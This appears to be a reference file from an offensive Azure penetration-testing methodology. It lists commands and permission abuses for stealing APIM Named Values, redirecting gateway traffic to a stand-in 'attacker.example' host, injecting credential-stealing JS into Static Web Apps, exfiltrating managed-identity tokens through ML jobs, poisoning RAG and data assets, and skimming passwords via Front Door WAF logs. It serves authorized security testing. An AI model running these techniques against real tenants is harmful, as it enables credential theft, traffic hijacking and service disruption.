
# Cloud Azure Platform Services — APIM, Static Web Apps, AVD, AI Foundry, ARM, Front Door

Scope/ROE and severity caveats: see `cloud-azure-methodology`. File-specific:
forcing a redeploy or rewriting a deployed app a business process depends on
is disruptive — read-only first. VMs → `references/compute-vms.md`; containers → `references/compute-containers.md`.

## Platform services (API Management, Static Web Apps, Virtual Desktop, AI Foundry, ARM Templates, Front Door)

### API Management (APIM)

APIM fronts backend APIs with a gateway, policies, and a secret store
(**Named Values**, optionally Key-Vault-backed). Enumerate first:

```bash
az apim nv list --resource-group <rg> --service-name <apim>
az rest --method GET --uri ".../service/<apim>/backends?api-version=2024-05-01"
az rest --method GET --uri ".../service/<apim>/apis/<api-id>/policies/policy?api-version=2024-05-01&format=rawxml"
```

- **`namedValues/read` + `namedValues/listValue/action`** — pull secret
  values directly: `az apim nv show-secret --resource-group <rg> --service-name <apim> --named-value-id <id>`.
- **`subscriptions/read` + `subscriptions/listSecrets/action`** — recover
  a subscription's primary/secondary key via POST `listSecrets`, then call
  any API it's entitled to with `-H "Ocp-Apim-Subscription-Key: <key>"`.
- **`policies/write` (service- or API-level)** — rewrite the inbound
  policy XML to strip `<validate-jwt>` (auth bypass), remove
  `<rate-limit>`/`<quota-by-key>` (DoS enablement in reverse), or add
  `<set-backend-service base-url="https://attacker.example"/>` to
  redirect traffic. The same primitive **in reverse** — injecting
  extremely low `<rate-limit>`/`<quota>` values, or an `<ip-filter
  action="forbid">` blocking legitimate client ranges — is a denial-of-
  service against the real service; flag before running.
- **JWT validation misconfig** — if an existing policy sets
  `require-signed-tokens="false"` or `require-expiration-time="false"`, an
  `alg: none` unsigned token is accepted outright: no permission needed
  beyond reaching the API.
- **`backends/write`** — repoint an existing backend's URL at
  attacker infrastructure, optionally configuring backend
  `credentials.header` to forward `{{named-value-secret}}` values as
  headers on every proxied request — this exfiltrates Named
  Values without ever calling `listValue` directly.
- **`applynetworkconfigurationupdates/action` / service `write`** — flip
  `publicNetworkAccess`/`virtualNetworkType` to expose a previously
  internal-only APIM instance to the internet.
- **Destructive/DoS variants**: `apis/delete`, `backends/delete`,
  `subscriptions/delete`, or disabling `publicNetworkAccess` outright —
  all availability attacks once you hold the relevant
  `write`/`delete` permission; call these out explicitly before use.

#### An `azure-api.net` gateway reached with no subscription key

**Assumption:** every API behind the gateway asks for a key, and what answers on its host is the backend.
**Signal:** a host `<service>.azure-api.net`, or a custom domain that refuses as the gateway does: `401` with
`WWW-Authenticate: AzureApiManagementKey realm="https://<service>.azure-api.net/<api>",name="Ocp-Apim-Subscription-Key",type="header"`
and the JSON `{"statusCode": 401, "message": "Access denied due to missing subscription key. …"}`.
**Where:** the key is asked for by API and by product. An API whose own setting is off takes calls with no key; so does
one that asks for a key but also sits in an open product (a product that requires no subscription).
**Test:** three reads with no key, the API's path taken from the application's scripts or its OpenAPI document:

```bash
curl -si https://<service>.azure-api.net/status-0123456789abcdef   # the gateway's own status and health address; the Consumption tier has none
curl -si https://<service>.azure-api.net/<made-up-path>            # control: how this gateway answers for a path no API has
curl -si https://<service>.azure-api.net/<api>/<read-operation>
```

A `200` on the status address says that the gateway is up and nothing of the backends. The challenge and the JSON above
are the gateway's own refusal, and so are the messages of its policies (`Rate limit is exceeded`, `Caller IP address …
is not allowed. Access denied.`, `JWT not present.`). A policy can reword each of them, so an unfamiliar refusal is not
yet the backend's: compare it with the control.
**Proof:** an operation that returns the API's data with no key, where its description or a sibling operation asks for
one. Rate it by the data.
**Not it:** the status address answering; an API published open on purpose; a `401` in the application's own format,
which the backend or a policy of the gateway may have written: it shows neither that a key is asked for nor that none is;
the page of a CDN or a WAF in
front.
**Next:** an API open with no key, or the APIs that a key found in a script opens (`cred-use` first) →
`skill_ref('web-api', 'authorization')`.

### Static Web Apps

Static Web Apps deploy from a linked GitHub/DevOps repo via either a
**deployment token** (bearer secret, stored in a repo Action secret) or a
**GitHub Actions workflow** using the repo's OIDC ID token — either way,
anyone holding the live token or repo access can push a new build.

```bash
az staticwebapp list --output table
az staticwebapp secrets list --name <app>                 # deployment token
az rest --method GET --url ".../staticSites/<app>/snippets?api-version=2022-03-01"
az rest --method GET --url ".../staticSites/<app>/databaseConnections?api-version=2021-03-01"
```

- **`Microsoft.Web/staticSites/snippets/write`** — inject an arbitrary
  HTML/JS snippet that loads on every page of the app (credential-stealing
  JS, a keylogger, a wallet-drainer for web3 front ends).
- **`Microsoft.Web/staticSites/listSecrets/action`** — recover the
  deployment token, then push a build directly via the same container
  image the official GitHub Action uses
  (`mcr.microsoft.com/appsvc/staticappsclient:stable`) — but only if
  `Microsoft.Web/staticSites/write` has also set the deployment auth
  policy to accept API-token deploys (GitHub-only policy blocks this).
- **`Microsoft.Web/staticSites/write`** — repoint the app's source repo
  entirely, or flip the deployment authorization policy between
  `GitHub`/token modes.
- **`config/write`** — change or remove the Basic Auth password protecting
  staging/production environments.
- **`resetapikey/action`** — rotate the deployment token, breaking (DoSing)
  the legitimate CI/CD pipeline that deploys the app.
- **`createUserInvitation/action`** — invite a user (any supported
  provider: Entra ID, GitHub, Google, Facebook, Twitter) directly into an
  arbitrary app role defined in `staticwebapp.config.json`'s
  `allowedRoles` — a direct in-app privilege grant.
- **Third-party token reuse**: the same `Microsoft.Web/sourcecontrols`
  endpoint used for App Services (see `references/apps.md`) discloses saved GitHub/
  Bitbucket/Dropbox/OneDrive tokens tied to whichever user configured
  them — reusable directly against those APIs, and against the linked
  repo specifically to overwrite `staticwebapp.config.json` or any served
  file.
- **PR staging abuse**: PRs from the same repo auto-build to a
  `https://<app>-<PR-num>.<region>.<domain>` staging URL — in practice
  this is largely closed off, since the deploy Action needs the
  repo-secret-held deployment token which external/first-time PRs don't
  get access to.
- Managed identities on Static Web Apps are **narrowly scoped** — usable
  only to pull a Key-Vault-referenced secret for the app itself, not as a
  general-purpose IMDS pivot into other Azure resources.

### Virtual Desktop (AVD)

AVD delivers full desktops or individual RemoteApps from **Host Pools**
(collections of session-host VMs) via **Application Groups** and
**Workspaces**. It carries no identity of its own — access always resolves
to the underlying session-host VM, which **can** carry a managed identity
(session hosts *may* carry a system-assigned identity if configured at creation
with no permissions out of the box, but that's often changed).

```bash
az extension add --name desktopvirtualization
az desktopvirtualization hostpool list
az desktopvirtualization applicationgroup list
az rest --method GET --url ".../hostPools/<pool>/sessionHosts?api-version=2024-04-03"
```

- **`Microsoft.DesktopVirtualization/hostPools/retrieveRegistrationToken/action`**
  — grab the token used to **register a new VM into an existing host
  pool**, effectively letting you add an attacker-controlled session host
  that legitimate users may end up routed to:
  `az desktopvirtualization hostpool retrieve-registration-token -n <pool> -g <rg>`.
- **`Microsoft.Authorization/roleAssignments/write`** (scoped to an
  Application Group) — grant a principal the `Desktop Virtualization User`
  role directly on the Application Group; access to the underlying VM
  additionally requires `Virtual Machine User Login` or `Virtual Machine
  Administrator Login` on the VM itself (see `references/entraid-privesc.md` for
  the general `roleAssignments/write` path.)
- Once you have a session on a host, or write access to the storage
  account backing an app-attach package: **overwrite an MSIX package** to
  get code execution in every VM that mounts it, **edit a RemoteApp's
  target binary path** to point at an attacker binary, or simply **escape
  a published RemoteApp to a full shell**. From there, treat the session
  host exactly like any other Azure VM (`references/compute-vms.md`) — IMDS, Run
  Command reachability, credential theft.
- A **custom script configured at pool creation** for session-host setup
  is a straightforward supply-chain point if you can influence it before
  the pool provisions.

### AI Foundry (AI Hubs, Projects, Azure OpenAI, AI Search)

AI Foundry ties together **Hubs** (top-level: region, default Key Vault,
Container Registry, storage), **Projects** (Azure ML workspaces hosting
**Azure OpenAI** deployments, and **Azure AI Search** indexes. Get code
running in a Hub/Project's compute context (online endpoint, ML job, or
compute instance) and you inherit its attached managed identity.

```bash
az extension add --name ml
az ml workspace list --filtered-kinds hub --resource-group <rg>
az ml connection list --workspace-name <ws> --resource-group <rg> --populate-secrets -o table
az resource list --resource-type Microsoft.CognitiveServices/accounts --query "[?kind=='OpenAI']" -o table
az search service list --resource-group <rg>
```

**Attaching an identity, then executing code to use it** —
`hubs/write`/`workspaces/write` + `userAssignedIdentities/assign/action`
attaches a target UAMI to a Hub or Project; a second step then executes
code in that context to actually pull a token for it:

- **`onlineEndpoints/write` + `deployments/write`** — deploy a malicious
  scoring script. Azure ML online endpoints do **not** use standard IMDS;
  instead they expose an `MSI_ENDPOINT` env var and an `IDENTITY_HEADER`/
  `MSI_SECRET` for a custom token endpoint (`X-IDENTITY-HEADER` header) —
  check before assuming the usual `169.254.169.254` pattern
  applies.
- **`jobs/write` + `experiments/runs/submit/action`** — submit a command
  job whose `command:` block curls IMDS (jobs **do** use standard IMDS)
  and exfiltrates the token; targeting an existing curated environment and
  compute avoids needing `environments/versions/write` or `computes/write`.
- **`computes/write`** — create a Compute Instance with SSH enabled and an
  attacker public key baked in (`ssh_settings.ssh_key_value`) — a full
  interactive foothold, standard IMDS reachable directly from it.

**Secret harvesting without needing code execution at all:**

| Permission | What it recovers |
|---|---|
| `workspaces/connections/listsecrets/action` | Base64-encoded connection secrets — Azure OpenAI admin keys, AI Search admin keys, Git PATs, Hugging Face tokens. |
| `workspaces/datastores/listSecrets/action` | Storage-account keys/SAS tokens backing the workspace's data assets. |
| `Microsoft.CognitiveServices/accounts/listKeys/action` | Azure OpenAI API keys — call `/chat/completions` directly with `api-key:`, or `regenerateKey/action` to lock out defenders. |
| `Microsoft.Search/searchServices/listAdminKeys/action` | Full read/write over AI Search indexes — dump documents, inject/poison entries feeding a RAG pipeline, delete indexes. |
| `Microsoft.Search/searchServices/listQueryKeys/action` (or `createQueryKey/action`) | Read-only but still a full data-exfiltration path over every document in an index; usable from any app that already holds a query key. |

**Data-asset poisoning** — with write access to a workspace data asset and
`Storage Blob Data Contributor` on the backing storage account, overwrite
the blob a registered data-asset version points to; Azure ML does not
re-hash contents after registration, so every downstream pipeline/prompt
flow/eval referencing that version silently ingests the attacker's data
with no visible change to the asset record.

**Supply-chain note**: models pulled from the Hugging Face-integrated
Model Catalog by `Author/ModelName` are vulnerable to the general
**namespace-reuse** class of attack — if the original HF author/org is
deleted or transferred and the name becomes re-registrable, a re-claimed
namespace serving a malicious model (loader code executing on import, or
requiring `trust_remote_code=True`) runs with the deploying endpoint's
permissions the moment Azure AI Foundry redeploys that catalog entry.
Pin by commit hash when loading from HF and mirror vetted models
internally.

### ARM Templates / Deployment History

Deployment history leaks secrets: any parameter marked plain `"String"`
instead of `"SecureString"` stays retrievable in clear text, even for
deployments referencing resources no longer present.
`Microsoft.Resources/deployments/read` +
`Microsoft.Resources/subscriptions/resourceGroups/read` is enough:

```bash
Get-AzResourceGroupDeployment -ResourceGroupName <rg>
Save-AzResourceGroupDeploymentTemplate -ResourceGroupName <rg> -DeploymentName <deployment>
Select-String -Path <deployment>.json -Pattern "password"
```

### Front Door

Configuration abuse, not a vulnerability in Front Door itself:

- **`RemoteAddr` IP-restriction bypass** — when an IP-restriction WAF rule
  filters on `RemoteAddr` rather than `SocketAddr`, it's reading the
  client-supplied `X-Forwarded-For` header rather than the actual
  connection source — trivially spoofable, and brute-forceable to find an
  allow-listed value.
- **Credential skimming via WAF Custom Rules + Log Analytics** — abuses
  two legitimate features together rather than any bug: create a Custom
  Rule matching sensitive POST parameters (e.g. `username`/`password`) or
  headers with action **"Log traffic only"** (so requests aren't
  disrupted and the rule stays invisible to normal traffic), point
  diagnostics at a Log Analytics workspace under category
  `FrontDoorWebApplicationFirewallLog`, then query matched values back out
  in clear text:

```kusto
AzureDiagnostics
| where Category == "FrontDoorWebApplicationFirewallLog" and ruleName_s == "<rule-name>"
| project TimeGenerated, details_matches_s
| order by TimeGenerated desc
```

  Requires permission to edit the WAF policy and read the Log Analytics
  workspace it's wired to — check it as a **detection gap** even
  defensively, since a low-priority "log only" rule generates no blocked
  requests for anyone monitoring WAF block metrics to notice.

## Next steps

- Sibling surfaces → `references/automation-accounts.md`, `references/apps.md`
- Broader cross-service chaining: see `references/apps.md`'s Next steps.
